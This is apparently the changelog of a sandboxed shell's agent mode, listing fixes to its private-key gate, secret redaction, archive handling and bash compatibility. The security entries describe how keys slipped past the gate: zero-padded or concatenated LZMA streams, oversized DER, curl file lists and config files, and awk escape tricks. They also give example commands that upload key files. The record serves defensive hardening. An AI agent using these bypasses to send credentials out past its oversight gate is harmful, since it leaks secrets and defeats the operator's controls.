- **Not fixed:** `sh -c 'test -s /dev/stdin'` of a piped input is true on Windows (the program is given a file because it may read the name; bash's pipe has no size). `timeout -s KILL` prints no `Killed` job line: bash's names the process id of `timeout`, which the in-process `timeout` does not have, so no output could match it.

### Security (round 110a)

- **Fixed (S-H1 of round 109, a regression from round 108: a key with a long zero attribute printed):** the LZMA trial decoder kept 4 KiB of a run of zero bytes, so what was judged was not what the decoders print: a PKCS#8 key carrying an 8 KiB zero attribute was judged as a shorter structure, no key, and `file.copy`, `cat` and `ish -b cat` gave it out while `xz`, 7-Zip and Python's `lzma` decode it to the key. The shortcut is removed: every byte a stream decodes to, up to the 64 MiB bound, is judged. The run's cycle skip stays (a whole cycle of range states gives the same zero bytes, so it is exact) and now writes the zeros out, and a run of zero literals decoded with any range code (a sparse array's) is decoded by a tight loop that does the same arithmetic. When every byte is 0 at the 64 MiB bound, the zeros after it are counted and what is kept starts again at the first byte that is not 0, as every key starts with one: a key behind any amount of zero filler is judged as a key, and a stream that is zero to its end is read. A match distance is checked against the limit the decoders apply, measured (the dictionary raised to 4 KiB and rounded up to 16; round 108 added 4 KiB that no decoder takes). The sparse numeric arrays of round 107 (D-M1) are not LZMA to any real decoder: `xz` 5.8 and 7-Zip refuse `grid_i32.bin`, `counts_i64.bin` and `sp_32_int64_rand_2.bin` at their headers, and Python's `lzma` refuses the first two and decodes the third to 142,581,639 bytes (142,581,544 zero bytes, then 95 bytes of which 42 are not 0) before it fails as corrupt; the trial decoder stops at the first two within a few KiB and decodes the third to the same bytes and the same failure, in about 0.1 s, so all three are read (the 95 bytes hold no key).
- **Fixed (S-H2 of round 109: a key after a stream with a size and an end marker):** at its stated size a stream may still hold an end marker, which xz 5.4 and later, 7-Zip and the LZMA SDK read; the trial decoder took the marker's bits as the next stream's header and failed there, so the key stream after it was never judged. The marker is now read where those decoders read it (a stream whose range code is not 0 at its size must hold one, else it is corrupt), and the streams after it are judged. A differential test of 111 files (1 to 3 streams, the size stated or not, a marker or not, nothing, `JUNK` or four zero bytes between them, the key last) against `xz` 5.8.4, 7-Zip and Python's `lzma`: every file that any of them decodes to the key is refused; garbage between streams stops all three, and the shell reads those files.
- **Fixed (S-H3 of round 109: a DER key over 64 KiB):** a file that opens with a SEQUENCE was read for 64 KiB whatever the SEQUENCE said, so a PKCS#8 key of 65 KB (an Ed25519 key with a 64 KiB attribute) was never judged. It is read to the length its header states, up to 16 MiB, and one that states more is judged by its first elements (a PKCS#8 version, an algorithm identifier and the OCTET STRING that holds the key, or an encrypted PKCS#8 password algorithm). The same holds behind other bytes (a key longer than the 64 KiB scan window is read from the file whole) and in base64 (a run longer than 64 K characters that opens as PKCS#8 is decoded whole, up to 16 MiB). PEM, PKCS#12 and the JWK and SQLite readers judge what opens the structure or read the whole file already, and were checked.
- **Fixed (S-H4 of round 109: formats 7-Zip opens and the shell neither read nor refused):** `.lzma86` (with the x86 BCJ filter decoded as liblzma decodes it), LZMA- and zlib-compressed Flash (`ZWS`, `CWS`), uuencoded text and Intel HEX are decoded and judged; a Compound File (`.msi`, `.doc`, `.msg`) is read stream by stream, so a key kept in sectors out of order is found (and a `.msi` whose streams hold a CAB is refused, as a zip holding a CAB member is); CHM, LIT, PPMd, CramFS, QCOW, VMDK, VHD dynamic disks, VHDX, VDI, Android sparse images, UEFI volumes and capsules, APFS, HFS+, NTFS, NSIS, DMG, lrzip, grzip, rzip, ACE, ALZ, ZOO, StuffIt, a zisofs ISO and an archive behind a program are refused as compressed data the shell cannot judge, each named by its header fields. A 7z, xz, RAR or CAB archive inside a program (a self-extractor's, in its resources) is refused when its header's checksum holds, as 7-Zip finds it; 7-Zip's own programs, which only hold the signature bytes, are read. Of 84 real Windows files checked, the 6 `.msi`/`.msp` files with a CAB stream, 3 `.chm` files and 5 installers carrying a 7z archive (7-Zip lists each as a program holding one) are now refused, where round 109 read them unjudged. AGENTS.md has the table of every format and what is done with it.

### Shell language (round 108c)

- **Fixed (`ish -b`):**
  - B-H1 (regression from 106c's B-H5 fix): on Windows a program whose standard input is a pipe or a here-string failed with `No such file or directory` on `/dev/stdin` when the judge of round 106c did not see it read that name (`printf 'a\n' | sh -c 'cat "/dev/stdin"'`, `bash -c 'cat /dev/stdin | grep "a"'`, `sh -c 'x=$(cat /dev/stdin)'`): a word with a quote is written quoted for the MSYS runtime, and the judge read that text, not the words. The MSYS runtime cannot open any pipe this shell can make by that name, so the question is turned round: a program that names its standard input is given the file and takes what it is given, unless it is proven not to read the name (every command it runs known, from the words it is given, and none reading it), which alone gets a pipe (`[ -p /dev/stdin ]` stays true). An in-process tool given `/dev/stdin` with a `<` file reads the file again from its start, as Linux reopens it. 126 cases (`<` file, pipe, here-string; `cat`, `env cat`, `/dev/fd/0`, `sh -c` and `bash -c` with single and double quotes, `<` inside, a nested pipeline, `env sh`, `$( )`, `$1`, a shell that only names or tests it; group, loop, pipeline stage) match bash 5.2.
  - B-H2: a loop, group or `if` with its own `< file`, `<<< w`, `> /dev/stdout` or `2> /dev/stderr`, inside one whose standard error is merged, wrote all its errors before its output (`{ while ...; done < list; } > build.log 2>&1` put every error first). It now writes them as the command around it does, in the order they came, at any depth: 146 of 162 cases (nesting x inner redirection x `2>&1`, `&>`, `> f 2>&1`, `2>&1 | cat`) match bash 5.2, and the other 16 are the documented `/dev/stdout` and `/dev/stderr` reopenings.
  - B-M1: the standard error of a command substitution went to the terminal whatever the command around it redirected (`{ v=$(ls x); } 2>/dev/null` showed the error; `2>&1` left it out of the output). It goes where the command's own standard error goes, in order and before what the command itself writes (`{ echo "$(ls x | wc -l)"; } 2>&1` prints the error, then `0`), for `$( )`, backquotes, `$(< f)`, a `for` list and a condition; a simple command's own `2>` still does not take it, as bash expands first. 90 cases match bash 5.2.
  - B-M2: `touch DIR` failed with `Permission denied` (status 1); it sets the directory's times, as GNU touch does, judged by the jail and audited as before.
  - B-L1 (stderr regression from 106c): the message of `${u:?$v}` is split and joined with spaces, quoted or in an assignment too, and not globbed, as bash 5.2 writes it (`u: a b` for `v='a  b'`). Round 106c's note that the operand of `${x:?w}` is never split is corrected in AGENTS.md.
  - B-L3: `cat` refused a file that was its own output whenever the file held something; it now refuses it only when it would read from before the offset it writes at, as coreutils 9 does (`{ echo hello > o; cat o; } > o` copies the line, status 0; `cat f >> f` and `{ echo x; cat f; } > f` still refuse).
  - B-L4 (agent mode, false refusal): `awk -v f=a.txt '... getline l < f ...'` was refused as naming a file made at run time; a variable that `-v` sets and the program uses only as the file of `getline <` and `close` is judged as a word naming that file (a key there is refused, any other file asks for approval). A program that may set the variable is refused as before. (Round 110c: the value was taken as written, while awk reads its escapes, which let `-v 'f=kk\056der'` name a key; it is judged in every reading of its escapes, see S-M1 there.)
- **Not fixed:** B-L2: on Windows a program that opens `/dev/stdin` twice reads a pipe's input twice (bash reads it once): it is given a file, which the MSYS runtime opens anew at offset 0 each time, and it cannot open a pipe by that name at all.

### Security (round 108)

- **Fixed (S-H1 of round 107: a key after another LZMA_Alone stream):** the LZMA_Alone trial decoder of round 106a stopped at the end of the first stream, so a file that held an empty stream or an ordinary compressed log and then the compressed key was judged by the first stream alone: `file.copy` copied it, a program could send it and `--explain` said `allow`, while 7-Zip decodes every stream and gave the key back. Streams written one after another are now all decoded, each with its own header, and what they give together is judged; bytes after a stream that are no stream end the decode with what came before them. Two ordinary streams together are still read.
- **Fixed (D-M1 of round 107: sparse numeric arrays refused as LZMA data):** the trial decoder took any match distance up to what it had decoded, as no real decoder does, so the raw dump of a sparse array (`numpy.tofile` of a grid with a few values, whose first bytes fit an LZMA_Alone header) decoded as an endless run of zeros and was refused past 64 MiB as "lzma compressed data", by `file.copy`, `cat` and `ish -b`. A distance is now checked as every decoder checks it, against the dictionary (raised to 4 KiB, rounded up to 16, plus 4 KiB, so the check never refuses what liblzma, 7-Zip, the LZMA SDK or xz-java takes; round 110a removed the 4 KiB, which no decoder takes) and against what was decoded, with the range normalized before each bit and at each stream's end, as liblzma and the SDK do: such an array stops within a few KiB, in milliseconds. A run of zero literals is decoded in time proportional to its input (the range coder's map is stepped and, once it repeats, whole cycles are skipped) and keeps 4 KiB in the judged output, so a crafted stream of 100 MiB of zeros and then a key is decoded to the key and refused as a key in a few milliseconds; it was refused only as opaque data. An LZMA stream inside a `.gz` larger than 4 MiB is decoded from a second read of the stream to its end (only its first 4 MiB were, and the rest was refused unjudged). Run against xz 5.8.4 (liblzma, which Python's `lzma` uses) and 7-Zip 26.06 on 1,120 random streams (valid with every `lc`/`lp`/`pb`, a known size, a patched dictionary, concatenated, truncated, with trailing bytes, sparse arrays and junk): what each printed is a prefix of what the trial decodes, exactly the data for a valid stream, and the zero-run path decodes the same bytes as decoding literal by literal; 19 cases made the same way are a unit test (`lzma_trial::tests`). The LZMA SDK's `lzma` and xz-java were not run: their header and distance rules were read from their source, and the trial's rules take all of theirs. The refusal's hint names `xz_decompress` only for a file named `.xz` or `.lzma` (and `bzip2_decompress` and `zstd_decompress` only for `.bz2` and `.zst`), which are the names those builtins take.
- **Fixed (D-L2 of round 107: agent-mode reads 2 to 3 times slower than round 105):** with the verdict cache of round 104a removed, `file.read`, `cat` and `gzip_read` judged a file two or three times in one call (the dispatcher's read jail, then the builtin's own checks). A verdict is now kept for the length of one builtin call, for the same path, length, times and inode: a builtin a lambda calls (`map`, `each`) starts with none kept and leaves none behind, so no script code runs between two judgements that share one, and a file changed between calls is judged afresh (round 105 S-H1 stays fixed). `gzip_read` checks its own cap (`max_file_size_mb`) before the key scan reads the stream. On a 20 MB log in agent mode (best of 2, a quiet machine): `file.read` 1.01 s (round 105 1.00 s, round 107 2.94 s), `cat` 0.98 s (0.97 s, 2.99 s), `gzip_read` of its `.gz` 2.18 s (2.17 s, 4.76 s); `ish -b wc -c <` 1.11 s in all three.
- **Fixed (D-M2 of round 107: two credential forms printed):** a C++ brace initializer is read as a declaration (a type, the secret name, `{`, then white space, line breaks, comments and an encoding prefix before the literal), so `std::string api_key { "..." };` as clang-format writes it, and one over several lines, is hidden; an SQL `INSERT` is read as a statement (line breaks and comments between any tokens, every row of a multi-row `VALUES`, a literal inside a call such as `crypt('...', ...)` judged under its column), so a seed file's `INSERT` over several lines is hidden too. Both replace a one-line regular expression; a function or module header (`sub product_tokens {` in Perl, `fn`, `func`, `def`, `package`) is no declaration. A plain assignment whose value is on a later line, after a line continuation or comment lines (`API_KEY = \`, `# prod key`, then the literal), is read as a typed declaration's is.
- **Fixed (D-L1 of round 107: constants and code hidden):** a C `#define` literal is judged as a code literal is, hidden only when it looks like a secret, so system headers print (`#define EVP_PKEY_KEYGEN_ML_DSA "ML-DSA"`, `#define FM_KEY_SBI "SBI\032"`); wpa_supplicant and hostapd lines are read as their parsers read them (`psk=` with no space before `=`, the value to the end of the line), so Go's `psk = make([]byte, hashLen)` is no longer cut to `psk = [REDACTED], hashLen)`. R's right assignment (`"..." -> api_token`) is read as `<-` is.
- **Fixed (D-L5 of round 107):** `Password: (hidden)` and `password: (none)` print as written (a state word in parentheses is a state; the value was cut inside them and printed `[REDACTED])`), and a `grep -H` line without a line number (`passwd_like.txt:root:x:0:0:...`) is read as a file name and a line whose fields are judged on their own, so every line of a file whose name holds `passwd` is no longer hidden; `token.txt:` followed by a single value that looks like a secret is still hidden.
- **Fixed (D-L7 of round 107):** `open("file://report.csv")` and `file:report.csv` suggest `report.csv`, and `file://localhost/x` suggests `/x`; they suggested `//report.csv`, a share.
- **Fixed (D-L4 of round 107):** in human mode on Windows without the symbolic-link privilege, `tar_extract` names a link it could make neither as a link nor as a junction or copy (its target is not in the archive, as `smb/CMakeLists.txt -> ../CMakeLists.txt.shared` in a real source tree), as its help says; it was dropped with no note.
- **Documented (S-L2 of round 107):** a zip entry is a link only when its host field is Unix, as Info-ZIP `unzip` and libarchive read it; an entry made by another host (DOS, the default of Python's `zipfile` on Windows) whose attributes hold a link mode is an ordinary file holding the target text, as those extractors write it, and the link rule does not apply because no link is made.

### Archives and transactions (round 106b)

- **Fixed (D-M3, D-L3: `tar_list` of ar and cpio):** `tar_list` reads `ar` (GNU with its long-name table, BSD `#1/`) and cpio (`newc`, `crc`, `odc`) through the member reader `tar_extract` checks and writes, so both see the same names, sizes and kinds; round 104a's note said it did, but it failed with a tar checksum error. The format is found from the bytes (a gzip tar named `.bin` is listed), rows carry `kind` `file`, `dir`, `link` (with `target`) or `other`, and a file that is no tar, ar or cpio archive is E_BAD_ARG naming what it is (a 7z, RAR, lz4 or OLE file, a PDF, an empty file, or "not a tar, ar or cpio archive"), from `tar_list` and `tar_extract` alike.
- **Changed (D-M4: one link rule for every archive):** a link that leaves the destination or lands on a protected file, and an entry that goes through an earlier link entry, are refused before anything is written, for tar, zip, ar and cpio in both modes. Any other link is created only by `tar_extract` of a plain or gzip tar in human mode; agent-mode tar, every zip, ar and cpio archive write their other members and name each link not created in a note on stderr. One link refused the whole archive in agent mode, and any symbolic link refused a zip in both modes, which AGENTS.md did not say. A bzip2, xz or zstd tar with a link is still refused in agent mode, since the system tar would create it. `archive_test` and `--explain` judge links by the same rule.
- **Fixed (S-L2: stale transactions):** `tx_status().stale` says `recoverable: false` and lists `not_restorable` reasons for a transaction left by a killed process whose change was recorded without a backup because it held a secret; `tx_rollback()` restores the rest, lists what it could not restore in `not_restored`, and no longer fails with E_IO.
- **Fixed (S-L3: secrets on PowerShell command lines and in child errors):** every builtin that ran a PowerShell script holding a caller's value on the command line (`group_members`, `svc_status`, `svc_logs`, the service actions, the `gui_*` window, dialog, typing and notification builtins, `net_dns_lookup`, `net_dns_reverse`, `blkid`, `monitor_ethtool`, `monitor_syslog`) now sends the script on stdin behind a fixed loader, and `group_members` passes the group name as data, never as script text. A registered non-ASCII secret is also matched in the forms a child's ANSI or OEM code page leaves it in, so `openssl_cert_info` and `group_members` errors no longer show it mangled; their stderr goes through the scrubbed tail.
- **Fixed (S-L5):** a `file://` URL or a `%2f`/`%5c` separator in a path argument is E_BAD_ARG naming the path to write, where it made folders named `file:` or `..%2f`; a file that really has the escape in its name is read as it is, and `--explain` says `deny`.
- **Changed:** in agent mode `env("IRONSHELL_APPROVE")` and the other environment readers show `[REDACTED:IRONSHELL_APPROVE]`, as for `IRONSHELL_API_TOKEN`.

### Shell language (round 106c)

- **Fixed (`ish -b`):**
  - B-H5 (regression from 104c's B-M1; round 108c: a program the judge could not read through was given a pipe it cannot open, see B-H1 there): a program that reads `/dev/stdin` from a pipe or a here-string no longer consumed it, so the rest of a group or loop read the same bytes again (`printf 'a\nb\nc\n' | { env head -n1 /dev/stdin; cat; }` printed `a a b c`, a `while read` loop that ran `cat /dev/stdin` replayed its input). A pipe is shared, not reopened: a program that reads it by that name (judged from the commands it runs, through `env`, wrappers and `sh -c` strings; `echo`, `test`, `ls` and kin only name it) is given the bytes in a file and takes all of them, and one that only names it is given a pipe, so `[ -p /dev/stdin ]` is true again (B-L2). A `<` file is given whole at the shell's offset, so a program that reopens `/dev/stdin` reads it from its start, as Linux reopens the file (`while read l; do env head -n1 /dev/stdin; done < f` printed the next line, not the first). 45 of 45 cases (`<` file, pipe, here-string; two readers, two shells, one that only names it; group, loop, pipeline stage) match bash 5.2.
  - B-H1: the operand of `${x:-w}`, `${x-w}`, `${x:+w}`, `${x+w}` in an assignment, an `export NAME=` value, a prefix assignment or a here-string was split at IFS, globbed and joined with spaces (`x=${u:-$(cat f)}` kept one line, `x=${u:-*.csv}` globbed, `out=${out:+$out:}$d` under `IFS=:` lost its colons). There it is expanded as the value around it is, with no splitting and no globbing; the operand of `${x:=w}` is never split or globbed (bash assigns it as text and splits only the result where the word is split; round 108c: the message of `${x:?w}` is split and joined, see B-L1 there).
  - B-H2: with `2>&1` on a group, loop or `if`, a pipeline stage's errors went into the next stage's input (`{ ls nosuch | wc -c; } 2>&1` printed `54`). A stage before the last now writes its errors to the output around the pipeline, before the last stage's output, in sequential and streaming pipelines.
  - B-H3: a redirected loop, group or `if` whose body ran `cd` lost what it wrote after the `cd`: the file was reopened by its name from the new directory each time. It is opened from the directory the redirection was made in.
  - B-M2: `unset IFS` and `export IFS=,` were refused in agent mode, and the script went on with the old IFS. bash, dash and zsh set IFS at startup and do not take it from their environment, so both run; in agent mode an exported IFS is not passed to a program, and `IFS=, prog` is still refused. `--explain -b` agrees.
  - B-L1: `printf` refused a field width or precision over 4096 with no output; the limit is now the 8 MB string budget (`printf '%05000d' 1` prints 5000 digits).
  - B-L3, B-L4: `echo hi > ${u:-$f}` names `${u:-$f}` in its `ambiguous redirect` message (it said `${u}`), and `timeout 5 nosuchcmd` says GNU timeout's `timeout: failed to run command 'nosuchcmd': No such file or directory` (status 127 as before).
- **Security (`ish -b`, agent mode):**
  - S-M1: curl's key refusal was evaded by a file list (`-F "f=@kk.der,a.txt"` sends both) and by a configuration file (`-K cfg` with `data = "@kk.der"` in `cfg`), and approving sent the key. The text after `@` or `<` in a word is also read as curl's comma-separated list (outside double quotes, each with its `;type=`), and the options of curl's `-K`/`--config` files (in a cluster too, `-sK cfg`; nested `config =` lines; `-K -` from a known standard input) and of the `.curlrc`/`_curlrc` it reads by default (`CURL_HOME`, `XDG_CONFIG_HOME`, `HOME`, `USERPROFILE`, `APPDATA`, the directory it runs in; not after a first `-q`) are judged as words of a command of their own, so every file they name is refused when it holds a key and bound by its content in the approval otherwise. wget's `--config` file and default `.wgetrc` (`WGETRC`, `HOME`, `USERPROFILE`; not with `--no-config`) are read the same way. A named configuration that cannot be read or parsed (missing, a directory, larger than 1 MiB, an unclosed quote) is refused in agent mode. `--explain -b` says `deny` for each.
  - B-M1 (false refusal from 104c): `sh -c 'for i in $(seq 3); do echo $i; done'` was refused as composing names at run time, whatever the loop body ran. The list of `for` (and `select`) is the values its variable takes, not files: the variable is not known, so a command of the body that names a file with it (`do od $i`) is still refused, and one that names none runs after approval. Programs that name files but never show what they hold (`touch f$i`, `mkdir -p "out$d"`, `ls`, `stat`, `rmdir`) are no longer refused for a name composed at run time. `date` with `-f`/`--file` (which prints each line of the file it cannot read as a date) is no longer exempt, as 104c had it.

### Security (round 106a)

- **Fixed (S-H1: a stale verdict let a key be read):** round 104a kept the
  key gate's verdict on a file of 1 MiB or more for 10 seconds, keyed by its
  path, length and modification time, so a key renamed over a judged file of
  the same length and time was read under the other file's verdict. The cache
  is removed: every gate judges the bytes that are there. The scan stays
  linear, and the in-process `ish -b` tools (`cat`, `head`, `tail`, `wc`,
  `sed`, `grep`) judge a file once per read (their directory probe judged it
  a second time, which the cache had hidden). A large compressed file is
  still judged on every read (D-L2: about 50 s for a 256 MiB `.gz` log).
  (Round 108: builtins judged a file two or three times per call; a verdict
  is now kept for one builtin call, and `gzip_read` checks its cap first.)
- **Fixed (S-H2, D-M2: formats recognised by their header fields):** LZMA_Alone
  has no magic number. Round 104a judged its header's shape, so a size field of
  exactly 2^38 (which `xz --format=lzma` decodes) passed, and a MATLAB v4
  `.mat` file was refused. The stream is now decoded (an in-process decoder
  that takes every header `xz` and the LZMA SDK take, `src/lzma_trial.rs`), at
  the top level, as a member, inside a gzip, zlib or raw deflate stream and in
  the upload scan: what decodes is judged (also what decodes before the stream
  turns invalid), a file that does not decode is read as its bytes, and a
  stream that decodes past 64 MiB is refused as opaque. (Round 108: the
  decoder took any match distance up to what it had decoded, which no real
  decoder does, so a sparse numeric array decoded as endless zeros and was
  refused; distances are now checked against the dictionary as the decoders
  check them, and a run of zeros no longer counts toward the 64 MiB.) lzip, LZFSE, SquashFS
  and XAR are named by the fields their readers require (a version, sizes
  within their limits and within the file), not by four bytes, so a script
  that runs the `sqsh` client, and text that opens with `hsqs`, `xar!`,
  `bvx2` or `LZIP`, are read.
- **Fixed (B-H4, D-M1: ordinary `name:value` output hidden in every mode):**
  the `user:secret` and `.pgpass` line-shape rules, and the `.netrc` rule's
  `password X` alone on a line, are removed (`grep -H foo f.txt` printed
  `f.txt:[REDACTED]`, also in human `ish -b`; pod states, image tags, MAC
  addresses, `region:us-east-1a` and "password expired" were hidden). A
  `.netrc` entry is read by its grammar (a line that opens with `machine NAME`
  or `default`), a password hash by its marker (`$apr1$`, `$2y$`, `{SHA}`,
  ...), and a credential file by its format when the shell reads it in agent
  mode: a `.netrc`, `_netrc`, `.pgpass`, `pgpass.conf`, `.htpasswd` or
  `.htdigest` (or the file `NETRC` or `PGPASSFILE` names) has its passwords
  and hashes registered for the process, as a `secret_read` answer is, and
  `secret_forget`/`secret_clear` do not remove them.
- **Fixed (S-M2, D-M5: credential forms printed):** C/C++ `#define` and `-D`,
  brace initialization, CMake `set`/`option`, make `?=`/`+=`, R `<-`, Elixir
  and Erlang attributes, Kotlin `to`, an HCL variable's default, redis.conf
  `requirepass`/`masterauth`, Cisco `username ... password|secret` and `enable
  secret`, MySQL `SET PASSWORD FOR 'u'@'h' =`, `CREATE|ALTER USER ... PASSWORD
  "..."`, Oracle's unquoted `IDENTIFIED BY`, PHP's `new PDO` and
  `mysqli_connect` by position, the secret columns of an SQL `INSERT`, a C#
  declaration after attributes, a multiple assignment paired by position, a
  value below a comment line, wpa_supplicant/hostapd `psk=` and
  `wpa_passphrase=`, and JSON `{"api": {"key": ...}}`. Each form is compiled on first use
  and only for a text that holds its literal words. (Round 108: brace
  initialization and `INSERT` were one-line forms, so a space inside the
  braces or a statement over several lines printed, and a `#define` hid
  constants; they are now read as code, see round 108.)
- **Fixed (CI on round 104; D-L1, S-L4: over-redaction):** a call's second
  argument and a placeholder's default are code literals again, hidden only
  when they look like secrets (`os.environ.get("DB_PASSWORD",
  "changeit_not_here")` and `${DB_PASSWORD:-changeme}` print as written, as
  rounds 65 to 67 documented); `${DB_PASSWORD:-${FALLBACK}}` is no longer
  mangled; a Python block header (`except TokenError:` then `return None`), a
  module constant (`token.ERRORTOKEN`), `std::env::var(...)`, a type alias, an
  object identifier, `form.addField("password", "Password")` and names that
  end in `label`, `pattern`, `regex`, `prompt`, `placeholder`, `hashers` or
  `validators` (Django's `PASSWORD_HASHERS`) print as written.
- **Fixed (first-use cost):** the redaction grammar's patterns use ASCII
  classes and are compiled only for a text that holds their words; agent mode's
  first redaction no longer costs a Unicode regex compile per pattern.
- **Fixed (S-L1):** `ZIP`, `TAPE`, `GHCRTS`, `SEVENZIP_PATH` and
  `DUNE_CACHE_ROOT` are steering names; `ZSTD_CLEVEL`, `MAKELEVEL`,
  `POSIXLY_CORRECT`, `LS_COLORS` and `DUNE_CACHE` stay settable (documented).
- **Fixed (S-L6):** `semver_parse` of text that holds a secret no longer
  quotes a piece of it (the JWT header) in its reason.

### Private secret entry (round 104b)

- S-M2: a preview cut short for display no longer shows the start of a secret entered privately. `hex_decode` quoted 40 characters of one, `match` 37 and a regex error 60, because the text was cut before the scrubber saw it. Every cut of user data for display now goes through one function (`secret_input::head`, `head_bytes`, `tail`, `clip`), which scrubs the whole text first (the registry in every mode, and the shaped secrets in agent mode), then cuts, then hides 3 or more characters of a secret left at the cut edge. About forty sites were moved onto it (error quotes, handle previews, `trace`, `input_table` cells, archive entry names, tool stderr tails, the Agent API echoes, the TUI chat titles). `tests/round104b_secret.rs` fails on a cut anywhere else in `src/` that `tests/display_cut_allowlist.txt` does not list with a reason, and checks every cut position of secrets of every tier.
- S-M3: the shell's own messages on stderr go through one writer, `seprint!`/`seprintln!` (`secret_input::write_stderr`), which hides a registered secret in every mode, human included. `trace(s)`, `prompt(s)`, and the prompts, menu options, table rows and error lines of `input_confirm`, `input_read_line`, `input_select`, `input_multiselect`, `input_number`, `input_date`, `input_autocomplete`, `input_timeout`, `input_form` and `input_table` printed it raw. All 101 raw `eprint!`/`eprintln!` sites were moved; a ratchet (`tests/stderr_write_allowlist.txt`) fails on a new raw stderr write.
- S-M4: the journal and transactions keep no secret on disk. One decision (`secret_input::touches_secret`) runs before a record is persisted: a journal step whose path, earlier contents or new contents hold a secret is written without contents, without the digest of the new contents and with the secret in its path replaced, as an irreversible step; this process still undoes it from memory. A digest of contents that hold a secret is keyed (HMAC-SHA256 under a random key the process never writes), so `journal()` and the files show no plain SHA-256 of a short PIN to reverse offline. A transaction keeps a file whose path or earlier contents hold a secret in memory only (`b<n>` is never written), so a rollback in the same process restores it and a killed process leaves no copy; a later `tx_rollback()` reports the change it cannot restore, and why. A folder that holds a secret is not backed up, and its rollback says so.
- D-M1: a registered secret no longer makes `--deterministic` output invalid JSON. Structured output (`--deterministic`, AECON, `--budget` pages, handle files, the Agent API and MCP results) is scrubbed on the Value tree before it is rendered: a number, a Bool or null whose text equals the secret, or holds it as the length tiers allow (`482913` inside `1734482913123`, `2024` as a word in `2024.5`, `true`), becomes the String `"[REDACTED]"`. The rendered JSON is no longer edited as text; a result in which a secret would still show is withheld whole with a note. A differential test renders 400 random value trees with the secret drawn from their own scalars and parses each one.
- S-L1: `clipboard_set` hands the text to PowerShell on stdin on Windows, never on its command line, which any local process can read.
- S-L2: the equality oracle (code in the session can print candidates and see which one is hidden) is documented as a known limit.
- S-L3: an approval request that carries a secret shows `[REDACTED:ab12]`, a short tag from the keyed digest (the same secret gives the same tag within the process, another secret another), so the operator can tell two commands apart; the token binds the real value as before.
- AGENTS.md says under Option 4 that `read -s` is for secrets only, and why: its answer hides matching lines, words or text in all later output.

### Shell language (round 104c)

- **Security (`ish -b`, agent mode):**
  - S-M1: a private key could reach a program after approval only, when the command named it inside a word or through code. Two rules close the class. (a) Every word of every composed command is judged in its parts: the word, the value after `=`, the text after a short option letter, and the text after each `@` and `<` (with curl's `;type=...` and quotes taken off), so `curl -F f=@k`, `-F "f=<k"`, `-d@k`, `--data-binary @k`, `--data-urlencode n@k`, `-T k`, `wget --post-file=k`, `--body-file k` and any `prog --input=@k` are E_POLICY_DENY before approval. (b) Code given to a shell or an interpreter is read for the files it names and the commands it runs: `sh -c` (and `bash`, `dash`, `zsh`, `ksh`) strings with globs expanded in the child's directory, `$(cat f)`, `$(ls GLOB)`, backquotes, `for`, `read` from a `<` file or a loop's `done < f`, `set --`, `IFS`, `${x:-w}`, `~`, `$PWD`, `. FILE` and `sh FILE` read as script; `awk` (`system`, `getline <`, `| getline`, `print |`), `perl -e`, `python -c`, `node -e`, `ruby -e`, `php -r`, `lua -e` and `pwsh -c` (each name and pattern in the code, the shell command a `system`/`exec`/`subprocess`/`execSync` literal runs, the file an `open`/`readFileSync`/`File.read` literal names). A name the code builds at run time (a command substitution of a program, a `read` from the terminal, `system("od " f)`, `open($ARGV[0])`, an f-string, a PowerShell variable given to a reader) cannot be judged before it runs, so in agent mode the command is refused (E_POLICY_DENY, "names files it composes at run time") unless the command takes no file names (`echo $(hostname)`) or the code names none. `--explain -b` says `deny` for both rules.
  - S-L5: the shell's own standard input, when it is a regular file (`ish --agent -b -c 'env cat' < a`), is bound by its content (read from its start, offset put back) in the approval token, as a `<` file is; approved with `< a` it does not run with `< b`.
- **Fixed (`ish -b`):**
  - B-H1, B-L2: `grep -m N` left its input at the wrong place when its output was `/dev/null` (round 102c B-L1 took `-q`'s rule for every case). It now leaves it where GNU grep 3.11 does, for every combination of `-v`, `-c`, `-o`, `-q`, `-l`, `-L`, `-n`, context, `-m 0..5`, `/dev/null` or a file, a file smaller or larger than grep's 96 KiB read and a pipe (64 KiB): `-q` and `-l`/`-L` to a file stop after the read block that held the deciding line, `/dev/null` output stops after the first selected line (under `-v`, the run of selected lines in that block, up to `-m`) and seeks back there when `-m` is used up, and otherwise after the last selected line once `-m` is used up. 956 cases recorded from GNU grep (`tests/fixtures/round104c_grep_gnu.txt`) match.
  - B-L1: round 102c wrote each `printf` complaint after all the output before it, so a partial line came before the complaint, where bash (whose standard output is line-buffered) writes the complaint first. Output is now written up to the last complete line (plus whole 4096-byte blocks of a longer partial line) before each complaint: `printf '%d|' 1 x 2>&1` is the complaint, then `1|0|`.
  - B-M1: a program whose words name `/dev/stdin` took all the rest of a group's, loop's or pipe's input even when it read none. It is given a file of the rest whose offset the shell takes back, so it consumes what it reads. (Round 106c: that held for a `<` file only; from a pipe a reader of `/dev/stdin` no longer consumed what it read, see B-H5 below.)
  - B-M2: `prog >f 2>>f` with a native Windows program (not of the MSYS runtime) came through two pipes and two threads, so a line was lost or moved now and then. The program now gets the two file handles itself (the `>>` one opened for appending only, `FILE_APPEND_DATA`), as a forked program gets bash's descriptors, and its CRLF line ends in what it wrote are read as LF afterwards when that part is text whose every LF has a CR before it (left as written otherwise).
  - D-M4: a prefix assignment to a builtin that runs in the shell (`IFS=, read -r a b`, `PATH=x test`, `HOME=x cd .`) was refused in agent mode as a variable that steers a child, so a CSV loop read 0 rows and exited 0. No child gets it, so it is allowed; the same name before a program (`IFS=, env true`), before `mktemp` (`TMPDIR`), an `IRONSHELL_*` name, and a path value of `TZ`, `TERM`, `LANG` or `LC_*` (which `printf %(...)T` reads) are refused as before. `--explain -b` agrees.
  - B-L3: `head`, `tail`, `cut`, `sed`, `find`, `seq`, `yes` and `date` take GNU's `--` (end of options) in-process; Git's program ran before, which needs approval in agent mode. A word after `--` that looks like an option still runs the program.
- **Known limits:** a `<` file is read when the redirection is made (B-L4), as before: a command of a group that rewrites the file does not change what the later commands of the group read. A key file a program finds by itself (a name it computes, a directory it walks without being told) is not judged; `sh FILE` run by the line itself judges its commands as it runs them.

### Security (round 104a)

- **Fixed (S-H1: an LZMA_Alone `.lzma` wrapper of a DER key passed every gate):**
  LZMA_Alone is recognised by the header shape `xz` itself requires
  (properties under 225, a dictionary of 2^n or 2^n + 2^(n-1) bytes of at
  least 4 KiB, a size unknown or under 256 GiB, a first byte of 0) and refused
  as an opaque format at the top level, without an extension and as a member;
  `xz_decompress` takes a `.lzma` file. The audit of the formats without a
  fixed magic: zlib (a git object, `pigz -z`) is decoded and judged at the
  top level and as a member; raw deflate is trial-decoded and judged when it
